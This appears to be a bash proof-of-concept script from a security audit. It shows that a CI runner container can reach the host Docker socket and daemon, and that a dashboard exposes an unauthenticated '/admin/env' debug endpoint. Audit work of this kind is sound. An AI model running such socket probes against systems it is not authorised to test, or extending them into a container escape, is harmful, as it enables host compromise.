#!/usr/bin/env bash
# PoC A05: Security misconfiguration - Docker socket mounted in the runner.
# Confirms the socket is reachable from inside the runner and that the host
# daemon answers, so container escape = host compromise.
set -euo pipefail
cd "$(dirname "$0")/.."

echo "== PoC A05: Docker socket visible from the runner container =="
docker compose exec -T runner bash -c 'ls -l /var/run/docker.sock'
echo
echo "== PoC A05: host daemon answers a call from inside the runner =="
docker compose exec -T runner python3 - <<'EOF'
import socket, sys

# Talk to the Docker daemon over its unix socket from inside the runner.
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.settimeout(5)
s.connect("/var/run/docker.sock")
s.sendall(b"GET /_ping HTTP/1.0\r\nHost: localhost\r\n\r\n")
data = s.recv(1024)
print(data.decode(errors="replace").splitlines()[0])
assert b"200" in data, "docker daemon did not answer - PoC failed"
print("PoC A05: host Docker daemon reachable from runner: SUCCESS")
EOF
echo
echo "== PoC A05: dashboard debug endpoint exposed without authentication =="
curl -sS http://127.0.0.1:8080/admin/env | python3 -c 'import json,sys; d=json.load(sys.stdin); print("mirror:", d["mirror"]); print("python:", d["python"][:20])'
echo
echo "PoC A05: socket mount + unauthenticated debug endpoint: SUCCESS"
